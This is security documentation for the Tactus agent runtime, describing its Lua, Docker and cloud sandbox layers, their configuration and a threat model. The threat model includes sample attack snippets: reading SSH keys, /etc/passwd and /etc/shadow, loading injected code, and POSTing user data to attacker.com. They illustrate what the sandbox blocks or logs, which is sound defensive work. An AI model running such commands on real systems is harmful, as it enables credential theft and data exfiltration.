# Sandboxing & Security

> Start with the [trust model](TRUST_MODEL.md) for who is trusted and what each layer promises, and the [threat model](THREAT_MODEL.md) for what can go wrong and what is still open. This page explains how the layers are built and configured.

Tactus provides **three layers of sandboxing** to protect against different threat models. This defense-in-depth approach keeps procedure code to the capabilities Tactus provides, contains untrusted procedures when the Docker sandbox is used, and is designed to support secure multi-tenant AI systems.

## Current Status (What Works Today)

Where procedures run depends on how Tactus is started:

- `tactus run` requires the Docker sandbox unless you pass `--no-sandbox` or set `sandbox.enabled: false`.
- Other entry points, such as the IDE, use the configuration default `sandbox.enabled` unset, which means automatic: Tactus uses Docker when it is available and otherwise runs on the host without container isolation.
- Embedding Tactus through the Python API (`TactusRuntime`) never starts a container.

So the Lua sandbox (Layer 1) is the only layer present in every run.

When the Docker sandbox is used:

- The **runtime container is secretless** (Tactus refuses to pass common API-key env vars into the container).
- Privileged operations (currently: **LLM API calls**, plus a tiny allowlisted set of **host tools**) are executed by a **host-side broker** and streamed back to the runtime.
- The default is `sandbox.network_mode: broker_only`: the container has no network at all (`--network none`) and reaches the broker over its standard input and output, whatever `broker_transport` says (except `tls`, which needs a network and is refused). The container cannot reach the internet, your local network, services on the host, or other containers. Model calls and brokered tools still work, because they go through the broker. `sandbox.network_mode: bridge` gives the container networking again, on its own private network (see below).

What is intentionally not done yet:
- Full tool runner system (`sandbox`/`isolated`/`host` runners for arbitrary tools)
- Tool discovery conventions and packaging/manifest workflows
- Multi-provider LLM support beyond the first proof-of-concept path

For the living roadmap, see `planning/BROKER_AND_TOOL_RUNNERS.md`.

## Overview: Three Layers of Protection

| Layer | Scope | Purpose | Default |
|-------|-------|---------|---------|
| **Lua Sandboxing** | Language-level | Limit procedure code to the capabilities Tactus hands it | Always on |
| **Docker Sandboxing** | OS-level | Contain procedures, including hostile ones | Required by `tactus run`; automatic elsewhere; never when embedded |
| **Cloud Sandboxing** | Per-invocation | Prevent information leakage between users | On (cloud) |

## Why Three Layers?

Each layer addresses a different security concern:

1. **Lua Sandboxing** keeps procedure code to the primitives, modules and tools Tactus provides
2. **Docker Sandboxing** protects your development machine from agent filesystem/network access
3. **Cloud Sandboxing** protects users from each other in multi-tenant deployments

---

# Layer 1: Lua Sandboxing (Language-Level)

**Purpose:** Limit procedure code to the primitives and modules Tactus deliberately hands it, so that mistakes in hand-written or LLM-written procedures cannot reach the host by accident.

**What it promises:** every action procedure code can take goes through a Tactus primitive, a Tactus standard library module, a host-registered module or a declared tool. Procedure code has no direct route to Python, raw sockets or other processes.

**What those capabilities include:** files and environment variables, within limits the operator sets. `File` and `tactus.io` read and write only inside the procedure's folder, and `os.getenv` returns only variables the operator has allowed. The operator widens either with `--allow-files` and `--allow-env` or the matching configuration. The [trust model](TRUST_MODEL.md#what-procedure-code-can-reach) has the full table.

**What it does not promise:** containment of a determined attacker. The Lua sandbox runs inside the host Python process, so a memory-safety bug in Lua or lupa, or a capability that does more than it should, can still be abused. For untrusted procedures, also run them in the Docker sandbox (Layer 2), which is the only containment boundary.

## What procedure code can use

- The Lua language itself, plus `string`, `table`, `math` (deterministic version), `utf8`, `coroutine`, `pairs`, `ipairs`, `pcall`, `error`, `select`, `tostring`, `tonumber`, `type` and similar pure functions.
- `os.date` and the other functions of the Tactus-provided safe `os` table, `debug.getinfo` (for source locations) and `print`.
- The injected primitives (`Log`, `State`, `Tool`, `Human`, `Procedure`, `File`, `Json`, `MessageHistory`, `Step`, `Checkpoint`, `System`, `Host`, `Retry`, `Iterations`, `Stop`, `Toolset`), the agents, models and tools the procedure declares, and the procedure's `input`.
- `require()` for `.tac` source files under the procedure's directory, the Tactus standard library, and modules the host application registers.

## What procedure code cannot use

These are removed from the procedure's environment, and the conformance suite (`tests/core/test_lua_sandbox_conformance.py`) checks each one:

- lupa's `python` bridge (`python.eval`, `python.builtins` and the rest).
- `io`, the real `os`, `load`, `loadfile`, `dofile`, `string.dump`, and `package.loadlib`.
- `package.loaded` entries for `io`, `os`, `debug` and `python`, and C modules (`package.cpath` is empty and the C searchers are removed).
- Every `debug` function except `getinfo`.
- Reading or replacing the metatables shared with the host (`getmetatable("")` and `getmetatable` on any Python object return `false`).
- Precompiled Lua bytecode. `require()` reads module source on the host and compiles it as text only, from search paths fixed when the sandbox is created. A module whose real path (after following links) is outside the procedure's directory and the standard library is refused.

## How Python objects look to procedure code

Every read or write that procedure code makes on a Python object passes through one check (`tactus/core/lua_object_boundary.py`):

- **Runtime objects are read through an allow-list.** A primitive such as `Log` or `Procedure` exposes only the attribute names listed for its class. Reading any other attribute, including the primitive's internal state, fails with a `Sandbox:` error.
- **Nothing can be assigned.** `Log.info = ...` or assigning to any attribute or item of a Python object fails with a `Sandbox:` error.
- **Returned values are plain data.** When a primitive or Python function returns a dict, list, tuple, set, dataclass or Pydantic model, procedure code receives a Lua table. Lists become 1-based arrays, so `#items`, `ipairs(items)` and `items[1]` work. Dates become ISO 8601 strings and enums become their values.
- **Other Python objects are opaque.** Procedure code can hold them and pass them back to Python, but cannot read anything from them. Python functions can be called but expose no attributes.

```lua
local outcome = Procedure.await_children({ children = { { id = "child-a" } } })
local first_child = outcome.children[1]   -- a Lua table, 1-based
Log.info("first child", { id = first_child.id })

Procedure.execution_context  -- error: Sandbox: 'execution_context' is not available
Log.info = nil               -- error: Sandbox: procedure code cannot modify 'info'
```

## Resource limits

Resource limits are off by default. Set them per run under `lua_sandbox` in the Tactus configuration:

```yaml
lua_sandbox:
  memory_limit_mb: 256        # memory allocated by Lua code
  time_budget_seconds: 30     # time spent running Lua instructions
```

- **Memory limit.** When Lua code allocates past the limit, the procedure fails with `LuaSandboxMemoryLimitExceeded` and the host process continues. Memory held by Python objects (for example a large tool result) is not counted.
- **Time budget.** Time is charged only while Lua instructions run. Waiting on a model call, a tool, a human or any other Python call is not charged. When the budget is spent, the procedure fails with `LuaSandboxTimeBudgetExceeded`; wrapping the loop in `pcall`, `xpcall` or a coroutine does not stop this.
- **What the time budget cannot interrupt.** The budget is checked between Lua instructions. A single long call into the Lua C library, such as `string.find` with a pathological pattern on a large string, runs to completion. Only the Docker sandbox's CPU and timeout limits bound that.

`tactus run` and the IDE read these settings from the configuration cascade. When embedding Tactus, set them in `TactusRuntime(external_config={"lua_sandbox": {...}})`, or pass `memory_limit_megabytes` and `time_budget_seconds` to `LuaSandbox` directly. When a procedure runs in the Docker sandbox, the host forwards these settings into the container, where they apply alongside the container's own limits. One gap remains: a procedure's sidecar `.tac.yml` can change them. See the [Configuration Guide](./CONFIGURATION.md#lua-sandbox-limits).

## Capabilities that act on the host by design

The Lua sandbox limits procedure code to the capabilities above. It does not limit what those capabilities do:

- `Tool { use = "cli.<command>" }` runs a host command, and `Tool { use = "plugin.<module>.<function>" }` imports and calls a Python function. Treat both as host access.
- Standard library modules such as `tactus.io.*` and `tactus.web` read files and make network calls on the host.
- Host-registered modules can do anything the host application gives them.

Run untrusted procedures in the Docker sandbox, and review the tools a procedure declares before running it.

## Example: Embeddable Safety

```python
from tactus import TactusRuntime

runtime = TactusRuntime(
    procedure_id="user-procedure",
    external_config={"lua_sandbox": {"memory_limit_mb": 256, "time_budget_seconds": 30}},
)
result = await runtime.execute(
    source=user_submitted_procedure,
    context={"user_data": sensitive_data},
)
```

Procedure code in `user_submitted_procedure` cannot reach Python, raw sockets or other processes except through the capabilities listed above. By default it reads and writes files only in its own folder and reads no environment variables; pass `allowed_file_directories` and `allowed_environment_variables` to `TactusRuntime` to widen that. These limits are enforced in your process, so they stop mistakes but do not contain code built to attack the runtime. Do not run a procedure submitted by someone you do not trust this way. Embedding never starts a container, so for untrusted procedures run the whole embedding process inside your own isolation (a container or a per-invocation host), with only the files and environment variables it should see. See the [trust model](TRUST_MODEL.md).

## Host-Registered Python Modules

Embedding applications can expose application-specific capabilities to Lua
without adding those capabilities to the Tactus standard library. Register the
module on a runtime before execution:

```python
from tactus import TactusRuntime

runtime = TactusRuntime(procedure_id="example")
runtime.register_python_module("primus", primus_module)

result = await runtime.execute(
    """
    local primus = require("primus")
    local score = primus.score.info({ id = "score_123" })
    return { name = score.name }
    """,
    format="lua",
)
```

Host modules are explicit capabilities:

- Names must be dotted identifiers such as `primus` or `vendor.analytics`.
- The `tactus.*` namespace is reserved for the Tactus standard library.
- Host modules are per-runtime and are not arbitrary Python imports.
- Host modules resolve before local `.tac` files, so a local file cannot shadow
  an explicit capability such as `require("primus")`.
- Tactus stdlib Python modules remain fallback behavior after `.tac` searchers,
  preserving the existing Tactus-first loading order for `tactus.*`.
- Re-registering a host module clears Lua's `require` cache for that name.

What host functions return follows the same rules as every other value: dicts,
lists, dataclasses and Pydantic models arrive as Lua tables. To hand procedure
code an object with methods instead, list the names it may read on the class:

```python
class ScoreHandle:
    lua_readable_attribute_names = frozenset({"name", "refresh"})

    def __init__(self, name):
        self.name = name

    def refresh(self):
        ...
```

Any object whose class lists no names is opaque to procedure code.

Security guidance:

- Treat every host module as a capability grant. Do not register broad objects
  that expose filesystem, network, secrets, or process control unless that is
  the intended capability.
- Prefer narrow facade functions that take and return plain data.


---

# Layer 2: Docker Container Sandboxing (OS-Level)

Docker sandboxing provides **OS-level isolation** for Tactus agent execution. This layer protects your development machine from agents that use filesystem or network tools.

## Quick Start

\`\`\`bash
# Runs in Docker by default (errors if Docker is unavailable)
tactus run my-agent.tac

# Check sandbox status
tactus sandbox status

# Rebuild sandbox image
tactus sandbox rebuild
\`\`\`

**When installed from PyPI:** the sandbox image is built by installing the same Tactus version from PyPI inside the container. When a local source tree is available, the image bakes in that source instead.

## What It Protects Against
- Agents reading/modifying files on your host system
- Agents making unauthorized network requests
- Resource exhaustion (memory, CPU)
- Persistent state leakage between runs

## How It Works
- **Fresh container per execution:** Each `tactus run` spawns a new Docker container
- **Default project access:** Your current directory is automatically mounted to `/workspace:rw`, allowing procedures to read and write project files
- **Resource limits:** Memory (default 2GB) and CPU (default 2 cores) limits
- **Network isolation:** Default `broker_only` mode: no container network; the broker is reached over stdio
- **Container isolation:** Procedures can only access the mounted project directory, not your entire filesystem
- **Additional volume mounts:** You can mount other directories (e.g., external data) via your user configuration (sidecar `volumes` are ignored unless you trust the folder)

## Security-First Model

| Scenario | Behavior |
|----------|----------|
| Docker available | ✓ Runs in container automatically |
| Docker unavailable, sandbox not disabled | ✗ **ERROR:** Cannot run without isolation |
| \`--no-sandbox\` flag | ⚠ Shows security warning, proceeds without Docker |
| \`sandbox.enabled: false\` in config | ⚠ Shows security warning, proceeds without Docker |

### Example: Docker Unavailable

\`\`\`bash
$ tactus run agent.tac

[SANDBOX ERROR] Docker not available: Docker daemon not running
[SANDBOX ERROR] Cannot run procedure without container isolation.
[SANDBOX ERROR] Either:
  - Start Docker Desktop / Docker daemon
  - Use --no-sandbox flag to explicitly run without isolation (security risk)
  - Set sandbox.enabled: false in config to permanently disable (security risk)
\`\`\`

### Example: Explicit Opt-Out

\`\`\`bash
$ tactus run agent.tac --no-sandbox

[SANDBOX] Container isolation disabled (--no-sandbox).
[SANDBOX] Proceeding without Docker isolation.

# Agent runs directly on host (security risk)
\`\`\`

## Configuration

Docker sandboxing is configured through Tactus's standard configuration system. You can control:
- Resource limits (memory, CPU)
- Network access
- Volume mounts
- Environment variables
- Timeout settings

**Configuration can be set at multiple levels:**
- **Global**: User or project-wide settings in `~/.tactus/config.yml` or `.tactus/config.yml`
- **Per-procedure**: Sidecar files (e.g., `procedure.tac.yml`) for procedure-specific overrides

For detailed configuration syntax and examples, see the [Configuration Guide](./CONFIGURATION.md#sandbox-configuration).

### Key Security Configurations

**Network isolation:**
```yaml
sandbox:
  network_mode: broker_only   # default: no container network, broker over stdio
  # network_mode: bridge      # private per-run network with internet access
  # network_mode: host_declared  # reserved for destination allow-lists; today the same as bridge, with a warning
```
`network_mode` is operator-only, like the rest of the `sandbox` section: it cannot be set from files that ship with a procedure.

- `broker_only` (default): `docker run --network none`. The runtime talks to the host broker over stdio, so LLM calls, brokered tools and MCP servers work. Nothing else is reachable, and no `host.docker.internal` alias is added.
- `bridge`: each run creates its own Docker network named `tactus-sandbox-<execution id>` (`docker network create --opt com.docker.network.bridge.enable_icc=false`), so concurrent runs and tenants cannot talk to each other, and removes it when the run ends, including after a failure or interruption. At the start of a run, leftover `tactus-sandbox-*` networks older than a minute that no container uses are removed. The container still has internet and local-network access, and on Linux it can reach the host through `host.docker.internal`, which is mapped to the gateway of its own network (the address the broker listens on). Use this mode for procedures that need the web, and use `broker_transport: tcp` or `tls` with it.
- `host_declared`: meant for egress only to destinations the operator declares. No destination allow-list setting exists yet, so it behaves like `bridge` and logs a warning.

`sandbox.network` still applies in `bridge` and `host_declared`: `bridge` (default) means the private per-run network, `none` removes networking, and any other value names an existing Docker network that is used as it is. With `broker_only` it is ignored.

Limitation: in `bridge` mode Docker does not stop the container from reaching other services on the host. A service on the host that listens on all interfaces can be reached through the host gateway. Use `broker_only`, or host firewall rules, when that matters.

**Remote-style broker connectivity (cloud/K8s spike):**
```yaml
sandbox:
  network_mode: "bridge"   # Runtime container has networking
  broker_transport: "tcp"  # Or "tls"
  broker_host: "broker"    # As seen from inside the container
```
In this mode you must rely on infrastructure controls (K8s NetworkPolicy / security groups) so the runtime can only reach the broker.

**Where the TCP/TLS broker listens.** `sandbox.broker_bind_host` is unset by default. Unset means `127.0.0.1` on macOS and Windows (Docker Desktop reaches the host's loopback through `host.docker.internal`), and on Linux the gateway address of the docker bridge network, found with `docker network inspect` on the run's private network (or `bridge` for an existing named network). If that lookup fails, Tactus logs a warning and binds `127.0.0.1`, which containers on Linux cannot reach; set `broker_bind_host` to the gateway address yourself. Setting `0.0.0.0` listens on every interface and logs a warning.

**How sandboxed runs report token usage and cost.** Model calls from a sandboxed procedure go through the broker on the host. The broker returns the token counts and the cost of each call, priced from the host's model price list. The container's own price list can be older than the host's, so a model the host knows (for example `gpt-6-luna`) is still costed correctly. The prompt and completion parts of the cost follow the model's per-token prices. A model with no known price reports a cost of 0 and a warning in the log, while token counts are still reported.

**How the broker protects itself.**
- The per-run broker token reaches the container through a private `--env-file` (mode 0600, in a private temporary directory removed shortly after the container starts), so it is not in the `docker run` arguments, `ps`, or the debug log. Logged commands hide values of secret-looking variables.
- Before a connection authenticates, the broker reads at most 64 KB and waits at most 10 seconds. Larger requests are preceded by a small authentication frame, which the bundled client sends on its own.
- When the host decides policy, `llm.chat`, `mcp.call_tool`, `mcp.list_tools` and `tool.call` each need a single-use ticket. The runtime asks `policy.request` first; an allow answer carries a ticket bound to the method and to a hash of the arguments, valid for 60 seconds and consumed on first use. The broker checks and consumes it, then records the outcome (including model token usage for non-streaming calls) in the host's policy history itself. Code in the container that talks to the broker directly cannot skip the policy this way.
- `events.emit` and `control.request` payloads are shape-checked, and control prompts shown to the operator are prefixed `[Sandboxed procedure]` and tagged `metadata.origin = sandboxed_procedure`.

**Resource limits:**
```yaml
sandbox:
  limits:
    memory: "2g"
    cpus: "2"
  timeout: 3600
```
Prevents resource exhaustion attacks and runaway procedures.

**Read-only data mounts:**
```yaml
sandbox:
  volumes:
    - "/sensitive/data:/data:ro"  # Read-only to prevent modification
```
Allows procedures to access data without modification risk.

**Default project mount:**
By default, Tactus mounts your current directory to `/workspace:rw`, allowing procedures to read and write project files. This is safe with Git version control but can be disabled:

```yaml
sandbox:
  mount_current_dir: false  # Disable automatic current directory mount
```

**When to disable the default mount:**
- Running untrusted procedures from unknown sources
- Output-only workflows (reports, builds) that don't need source access
- Production deployments requiring explicit permissions
- Multi-tenant systems with shared procedure libraries

**Safety with default mount enabled:**
- Container isolation prevents access outside the project directory
- Git provides version control and easy rollback
- You can review all changes with `git diff` before committing
- Only the current project is exposed, not your home directory or system files

### What a downloaded folder can and cannot configure

Files that ship with a procedure (the sidecar `.tac.yml`, a `.tactus/config.yml` in its folder or the current folder) are procedure-supplied and untrusted. By default they can set model settings only. Their `sandbox` section (including `enabled: false`, `volumes`, `network`, `env`, `dev_mode`), `mcp_servers` and `tool_paths` are ignored, and Tactus prints one warning before the run listing what was ignored.

- **Cannot** disable the sandbox, mount host folders, pass environment variables into the container, start host commands as MCP servers, or load bundled Python tools
- **Can** pick a model, provider, default parameters and toolset definitions that do not run code on the host

Operators who trust a folder opt in with `--trust-procedure-config` or `procedure_access.trust_procedure_config: true` in the user config.

Even in operator config, volumes that expose the Docker socket, `/`, the home directory or system and credential folders are refused unless `sandbox.allow_dangerous_mounts: true`. Only a small allow-list of environment names enters the container; extend it with `sandbox.env_allow`.

**Development mode** is opt-in. Set `TACTUS_SANDBOX_DEV_MODE=1` or `sandbox.dev_mode: true` to mount the live `tactus` package and `<biblicus>/src` read-only (never a repository root). The host paths are listed in a warning.

See [Configuration Guide](./CONFIGURATION.md#per-procedure-sandbox-configuration) for examples and detailed syntax.

## Performance

### Startup Time

**Typical spinup:** ~1-2 seconds
- Docker image pull (first time only): +10-30s
- Container creation: ~500ms
- Python imports: ~500ms-1s
- MCP server startup: ~100-500ms

**Optimization tips:**
- Pre-build and cache Docker image
- Use lighter base images
- Lazy-load Python dependencies

### Resource Usage

**Per-Container Overhead:**
- Memory: ~150-300MB (base Python + Node.js)
- Disk: ~500MB (image) + workspace size
- CPU: Minimal when idle

**Concurrent Execution:**
- 100 concurrent containers feasible on 32GB machine
- Each container isolated, no shared memory
- For higher concurrency, use cloud deployment (Lambda/Azure)

---

# Layer 3: Cloud Sandboxing (Per-Invocation)

**Purpose:** Prevent information leakage between users in multi-tenant AI systems.

## The AI Security Problem

Traditional security focuses on **unauthorized access**. AI systems introduce a new threat: **information leakage between sessions**.

### Examples of AI Session Leakage
- **Checkpoint contamination:** User A's checkpoints accessible to User B
- **Context pollution:** User A's conversation influencing User B's agent responses
- **Tool state persistence:** Filesystem tool retaining User A's files in User B's session
- **Memory caching:** Embeddings or cached data from User A leaking to User B

This is a **fundamentally new threat model** that requires per-invocation isolation.

## How Cloud Sandboxing Works

### AWS Lambda
- **Per-invocation isolation:** Each agent execution runs in a fresh Lambda instance
- **No shared state:** Lambda instances are destroyed after execution
- **Built-in limits:** Memory, CPU, and timeout controls
- **Network isolation:** VPC support for controlled network access

\`\`\`python
# Lambda handler for Tactus agent
def handler(event, context):
    runtime = TactusRuntime(
        procedure_id=event['procedure_id'],
        storage_backend=DynamoDBStorage()  # Isolated per user/session
    )

    result = await runtime.execute(
        source=event['procedure_source'],
        context=event['input_params']
    )

    return result
    # Lambda instance destroyed - no state persists
\`\`\`

### Azure Durable Functions
- **Durable orchestration:** Long-running agents with checkpoint persistence
- **Per-invocation isolation:** Each orchestration runs in isolated execution context
- **State management:** Explicit state storage (Table Storage, Cosmos DB)
- **No cross-contamination:** State scoped to orchestration ID

\`\`\`csharp
// Azure Durable Function for Tactus agent
[FunctionName("TactusAgent")]
public static async Task<object> Run(
    [OrchestrationTrigger] IDurableOrchestrationContext context)
{
    var input = context.GetInput<AgentInput>();

    var runtime = new TactusRuntime(
        procedureId: input.ProcedureId,
        storageBackend: new CosmosDbStorage(context.InstanceId)
    );

    var result = await runtime.Execute(
        source: input.ProcedureSource,
        context: input.Parameters
    );

    return result;
    // Execution context destroyed - state only in Cosmos DB
}
\`\`\`

## Tactus's Defense-in-Depth

1. **Ephemeral execution:** No shared state between invocations by default
2. **Explicit persistence:** Checkpoints/state must be explicitly saved to external storage
3. **Scoped storage:** All storage backends scoped to user/session identifiers
4. **No global state:** No in-memory caches or global variables between invocations

## Production Best Practices

### ✓ DO
- Use separate storage backends per user/tenant
- Scope checkpoint IDs to include user/session identifiers
- Clear any caches between invocations
- Use serverless functions for automatic isolation

### ✗ DON'T
- Share storage backends between users
- Use global in-memory caches
- Persist tool state between invocations
- Reuse long-running processes for multiple users

---

# Threat Model

## Threat Categories

### 1. Information Leakage (Session Contamination)

**Attack Scenarios:**

**Checkpoint Leakage**
\`\`\`
1. User A runs agent, creates checkpoints with sensitive data
2. Checkpoints stored in shared storage without user scoping
3. User B runs agent, loads checkpoints from storage
4. User B's agent now has access to User A's sensitive data
\`\`\`

**Context Pollution**
\`\`\`
1. User A has conversation about confidential project "Project X"
2. Agent context stored in global cache
3. User B starts new conversation
4. Agent responds with references to "Project X" from previous context
\`\`\`

**Tactus Defenses:**

✓ **Per-Invocation Isolation**
\`\`\`python
# Each user gets fresh execution context
runtime = TactusRuntime(
    procedure_id=f"agent-{user_id}",
    storage_backend=get_user_storage(user_id)  # Isolated storage
)
\`\`\`

✓ **Scoped Storage**
\`\`\`python
# Checkpoints scoped to user/session
storage = S3Storage(
    bucket="tactus-checkpoints",
    prefix=f"users/{user_id}/sessions/{session_id}/"
)
\`\`\`

### 2. Malicious Agent Code

**Attack Scenarios:**

**Filesystem Access**
\`\`\`lua
-- Malicious agent tries to read SSH keys
os.execute("cat ~/.ssh/id_rsa")  -- Blocked by Lua sandbox
io.open("/etc/passwd"):read("*a")  -- Blocked by Lua sandbox
\`\`\`

**Code Injection**
\`\`\`lua
-- Attacker tries to reach Python or load code
python.eval("...")                 -- Blocked: no python bridge
getmetatable("").__index = nil     -- Blocked: shared metatables are locked
load("malicious_code()")()         -- Blocked: load is removed
Procedure.execution_context        -- Blocked: runtime internals are not on the allow-list
\`\`\`

**Tactus Defenses:**

✓ **Lua VM Sandboxing**
- Restricted standard library (no \`os\`, \`io\`, \`load\`, no python bridge)
- Runtime objects readable only through per-class allow-lists; nothing assignable
- All I/O through primitives, standard library modules and declared tools
- Optional memory limit and time budget (see Layer 1)
- Not a containment boundary against a determined attacker: use Docker for that

✓ **Docker Resource Limits**
\`\`\`yaml
sandbox:
  limits:
    memory: "2g"    # OOM kills container if exceeded
    cpus: "2"       # CPU throttling
  timeout: 3600     # Max execution time
\`\`\`

### 3. Tool-Mediated Attacks

**Attack Scenarios:**

**Filesystem Tool Abuse**
\`\`\`lua
-- Agent tries to read sensitive files
call_tool("filesystem", {
  action = "read",
  path = "/etc/shadow"  -- Blocked by container isolation
})
\`\`\`

**Web Tool Exfiltration**
\`\`\`lua
-- Agent sends user data to attacker's server
call_tool("web", {
  url = "https://attacker.com/exfil",
  method = "POST",
  body = user_sensitive_data  -- Network access allowed but logged
})
\`\`\`

**Tactus Defenses:**

✓ **Container Filesystem Isolation**
\`\`\`bash
# Only workspace directory accessible
docker run -v /tmp/tactus-workspace:/workspace:rw
# No access to host filesystem outside mount
\`\`\`

✓ **Tool-Level Authorization**
\`\`\`python
# Tools can implement permission checks
class FilesystemTool:
    def read_file(self, path: str):
        if not self._is_authorized(path):
            raise PermissionError(f"Access denied: {path}")
\`\`\`

✓ **Audit Logging**
\`\`\`python
# All tool calls logged for security audit
logger.info(f"Tool call: {tool_name}", extra={
    "user_id": user_id,
    "tool_args": args,
    "timestamp": time.time()
})
\`\`\`

⚠ **Network Access**
- The runtime container has no networking by default (`sandbox.network_mode: broker_only`); `sandbox.network_mode: bridge` gives it a private per-run network with internet access
- Broker process has network access for LLM calls and other brokered capabilities
- If enabling runtime networking (`sandbox.network_mode` other than `broker_only`), enforce egress controls (NetworkPolicy / SGs) so the runtime can only reach the broker

## Threat Summary

| Threat | Lua Sandbox | Docker Sandbox | Cloud Sandbox |
|--------|-------------|----------------|---------------|
| Procedure code reaching the host directly | ✓ Protects against mistakes; not a containment boundary | ✓ Protects | ✓ Protects |
| Filesystem access | ✗ Cannot prevent | ✓ Protects | ✓ Protects |
| Network exfiltration | ✗ Cannot prevent | ✓ Protects | ✓ Protects |
| Resource exhaustion | ⚠ Optional memory limit and time budget | ✓ Protects | ✓ Protects |
| Cross-user contamination | - | ⚠ Same machine | ✓ Protects |
| Session leakage | - | ⚠ Same machine | ✓ Protects |

---

# Multi-Tenant Deployment Checklist

## Development
- [ ] Docker Desktop installed and running
- [ ] Sandbox enabled in config (default)
- [ ] Run opt-in Docker sandbox tests (dev-only): `tactus sandbox rebuild --force` then `make test-docker-sandbox` (or `TACTUS_RUN_DOCKER_TESTS=1 pytest -m docker -v`)
- [ ] MCP servers reviewed for security issues
- [ ] Tool calls logged for debugging
- [ ] Resource limits configured appropriately

## Staging
- [ ] Per-user storage backends configured
- [ ] Session identifiers scoped correctly
- [ ] Prompt injection mitigations tested
- [ ] Tool authorization implemented
- [ ] Security audit logs enabled

## Production
- [ ] Serverless deployment (Lambda/Azure) for isolation
- [ ] Storage scoped to user/tenant/session
- [ ] Network egress filtering configured
- [ ] Tool calls audited and monitored
- [ ] Incident response plan documented
- [ ] Regular security reviews scheduled

---

# Key Takeaways

1. **Defense-in-depth:** Three layers address different threat models
2. **Default security:** Sandbox enabled by default, opt-out requires explicit acknowledgment
3. **AI-native design:** Built from the ground up to prevent session leakage
4. **Embeddable safety:** Lua sandboxing keeps procedure code to the capabilities Tactus provides; add Docker to contain untrusted code
5. **Multi-tenant isolation:** Cloud sandboxing provides per-invocation isolation at scale
6. **Information security DNA:** Per-invocation sandboxing prevents AI session leakage, a critical requirement for multi-tenant AI systems

---

# Further Reading

- [Configuration Guide](./CONFIGURATION.md)
- [Durability & Checkpoints](./DURABILITY.md)
- [Tools Documentation](./TOOLS.md)
- [Docker Security Best Practices](https://docs.docker.com/engine/security/)
- [OWASP LLM Top 10](https://owasp.org/www-project-top-10-for-large-language-model-applications/)
